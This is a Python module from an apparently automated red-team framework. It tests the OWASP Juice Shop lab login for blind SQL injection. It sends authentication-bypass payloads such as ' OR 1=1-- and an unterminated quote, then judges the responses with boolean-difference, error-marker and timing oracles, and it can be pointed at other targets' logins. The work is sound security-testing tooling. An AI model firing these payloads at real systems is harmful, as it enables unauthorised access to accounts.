"""Blind SQL injection on the Juice Shop login (Y-06; error-based form and timing wiring Y-15).

Juice Shop's `POST /rest/user/login` is injectable in the `email` field: `' OR 1=1--`
logs in as the first user. We send a true-condition and a false-condition payload and let
`BooleanDiffOracle` decide from the difference (the true one returns an auth token, the
false one does not). Timing is only added as corroboration when boolean already verified;
it can never carry a verdict on its own.

Error-based form (SRS M02-02): `judge_login_error_based` reuses the same `BooleanDiffOracle`
with a different signal -- an unterminated quote should surface a database error message that
a syntactically valid request never does. **Honest limitation:** the error-text markers in
`_has_db_error` are a best-effort generic list (common SQLite/Sequelize/Postgres/MySQL/Oracle
error strings), not confirmed against a live response from this lab target today; `test_sqli_
error_based.py` drives it only with canned response text.

Timing wiring (SRS M04-02): `run()` now accepts an optional `timing_sampler` so a caller can
supply repeated-sample timing and have it annotate an already-boolean-verified result, using
the same `TimingOracle` as before (unused by `judge_login` until Y-15 wired an argument in).
**Honest limitation:** no default live sampler is shipped here. A time-based payload needs a
DB-specific sleep function (e.g. `pg_sleep()`, MySQL `SLEEP()`); Juice Shop's backend is
SQLite via Sequelize, which has no built-in sleep function, so there is no genuine sleep
payload to sample on this particular lab target. `timing_sampler` is still real, injectable,
and unit-tested (a fake sampler proves the wiring), ready for a target that does support a
sleep payload.

Login wiring (2026-12-24, unseen-target follow-up to docs/evidence/red/2026-12-24_unseen-
target-dvwa.md): `run()` now accepts an optional `login` callable, the same pattern
`session.py` already uses (its `login=_juice_login` parameter) -- a caller that knows a
different target's login shape can supply its own `login(http, base_url, payload_email) ->
HttpResult` and get the same boolean/timing oracle, unchanged, judging that target's real
response instead. The default is still Juice Shop's own JSON `POST /rest/user/login`, wired
in as `_juice_login_attempt` below, byte-for-byte the same request this module always sent.
`judge_login` and `judge_login_error_based` -- the actual SQLi detection logic -- are not
touched by this: only how the two responses they are given get produced is now pluggable.

Success-check wiring (2026-12-24, PR #205's own follow-up): that same evidence file found the
`login` parameter alone was not enough against DVWA -- `_has_auth_token` only ever looks for
the literal word "authentication" in the body, a detail of Juice Shop's JSON reply, so it
could not tell a real DVWA login success from a real failure either. `judge_login` and `run()`
now also take an optional `success_check: Signal` parameter (the same `Signal` type
`BooleanDiffOracle` itself already defines), defaulting to `_has_auth_token`, unchanged. The
*mechanism* (`BooleanDiffOracle` diffing two responses on a signal) is exactly what it always
was; only which signal function is used is now pluggable, same as `login`.
"""

from collections.abc import Callable
from dataclasses import replace

from red.adapters.http import HttpResult, HttpTool
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle, Signal
from red.verify.oracles.timing import TimingOracle

LOGIN_PATH = "/rest/user/login"
TRUE_PAYLOAD = "' OR 1=1--"
FALSE_PAYLOAD = "' OR 1=2--"
ERROR_PAYLOAD = "'"  # unterminated quote: a syntactically broken query, not a true/false condition

# Attempts one login with the given (possibly injected) email value and returns the raw
# response, for the boolean/error oracle to judge. Same pattern as session.py's `Login`.
LoginAttempt = Callable[[HttpTool, str, str], HttpResult]

# Best-effort, generic DB error markers (see module docstring's honest limitation).
_DB_ERROR_MARKERS = (
    "sqlite_error", "sqlitedatabaseerror", "sequelizedatabaseerror", "syntax error",
    "ora-00933", "you have an error in your sql syntax", "unterminated quoted string",
)


def _login(email: str) -> dict[str, str]:
    return {"email": email, "password": "x"}


def _juice_login_attempt(http: HttpTool, base_url: str, email: str) -> HttpResult:
    """Default `login` for `run()`: Juice Shop's own JSON login API, unchanged from before
    this parameter existed (same URL, same body, one POST)."""
    url = base_url.rstrip("/") + LOGIN_PATH
    return http.request("POST", url, json=_login(email))


def _has_auth_token(result: HttpResult) -> object:
    """Login signal: a 200 that mentions an authentication token vs anything else."""
    return result.status == 200 and "authentication" in result.text.lower()


def _has_db_error(result: HttpResult) -> object:
    """Error-based signal: the response text names a database error."""
    text = result.text.lower()
    return any(marker in text for marker in _DB_ERROR_MARKERS)


def judge_login(
    true_result: HttpResult, false_result: HttpResult, *,
    timing: tuple[list[float], list[float], float] | None = None,
    success_check: Signal = _has_auth_token,
) -> tuple[Verdict, Proof]:
    """Pure decision, so a test can drive it with fixed responses and no network.

    `timing` is (baseline_ms, injected_ms, delay_ms); used only to annotate a verdict the
    boolean oracle already reached. `success_check` is the signal the two responses are
    diffed on; the default is Juice Shop's own "authentication" marker, unchanged.
    """
    verdict, proof = BooleanDiffOracle(
        true_result, false_result, signal=success_check,
        requests=[
            # "json" is the exact body, so Blue can replay the PoC against a virtual patch (O-07).
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={TRUE_PAYLOAD}", "json": _login(TRUE_PAYLOAD)},
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={FALSE_PAYLOAD}", "json": _login(FALSE_PAYLOAD)},
        ],
    ).judge()
    if verdict is Verdict.VERIFIED and timing is not None:
        baseline_ms, injected_ms, delay_ms = timing
        t_verdict, t_proof = TimingOracle(baseline_ms, injected_ms, delay_ms=delay_ms).judge()
        proof = replace(proof, observed=f"{proof.observed}; timing[{t_verdict.value}]: {t_proof.observed}")
    return verdict, proof


def judge_login_error_based(valid_result: HttpResult, broken_result: HttpResult) -> tuple[Verdict, Proof]:
    """Error-based form: a syntactically valid request stays error-free; an unterminated
    quote should surface a database error message the application never shows otherwise."""
    return BooleanDiffOracle(
        broken_result, valid_result, signal=_has_db_error,
        requests=[
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={ERROR_PAYLOAD}"},
            {"method": "POST", "path": LOGIN_PATH, "note": "email=valid-looking, no quote"},
        ],
    ).judge()


def _candidate(url: str, *, title_suffix: str = "") -> Candidate:
    return Candidate(
        domain="web_session",
        title=f"Blind SQL injection in login{title_suffix}",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


TimingSampler = Callable[[], tuple[list[float], list[float], float]]


def run(
    http: HttpTool, *, base_url: str = JUICE_SHOP, timing_sampler: TimingSampler | None = None,
    login: LoginAttempt = _juice_login_attempt, success_check: Signal = _has_auth_token,
) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it.

    `timing_sampler`, if given, is called only after the boolean oracle already verified, and
    must return (baseline_ms, injected_ms, delay_ms) -- see the module docstring for why no
    default sampler is wired in for Juice Shop specifically.

    `login`, if given, replaces only how the two attempts are made (e.g. a different login
    form, a CSRF token, a setup step) -- the default is Juice Shop's own JSON API, unchanged.
    `success_check`, if given, replaces only how a response is read as "logged in" or not --
    the default is Juice Shop's own "authentication" marker, unchanged. `BooleanDiffOracle`
    still does the actual diffing/judging, on whatever `login` and `success_check` return.
    """
    # `url` is only the candidate's reported target, always Juice Shop's own path by default;
    # a caller passing a different `login` is pointing it at that other target's own login.
    url = base_url.rstrip("/") + LOGIN_PATH
    true_result = login(http, base_url, TRUE_PAYLOAD)
    false_result = login(http, base_url, FALSE_PAYLOAD)
    boolean_verdict, _ = judge_login(true_result, false_result, success_check=success_check)
    timing = timing_sampler() if timing_sampler is not None and boolean_verdict is Verdict.VERIFIED else None
    verdict, proof = judge_login(true_result, false_result, timing=timing, success_check=success_check)
    return keep(_candidate(url), verdict, proof)


def run_error_based(http: HttpTool, *, base_url: str = JUICE_SHOP) -> VerifiedFinding | None:
    """Live attempt using the error-based form instead of the boolean true/false pair."""
    url = base_url.rstrip("/") + LOGIN_PATH
    broken_result = http.request("POST", url, json={"email": ERROR_PAYLOAD, "password": "x"})
    valid_result = http.request("POST", url, json={"email": "not-a-real-user@example.com", "password": "x"})
    verdict, proof = judge_login_error_based(valid_result, broken_result)
    return keep(_candidate(url, title_suffix=" (error-based)"), verdict, proof)
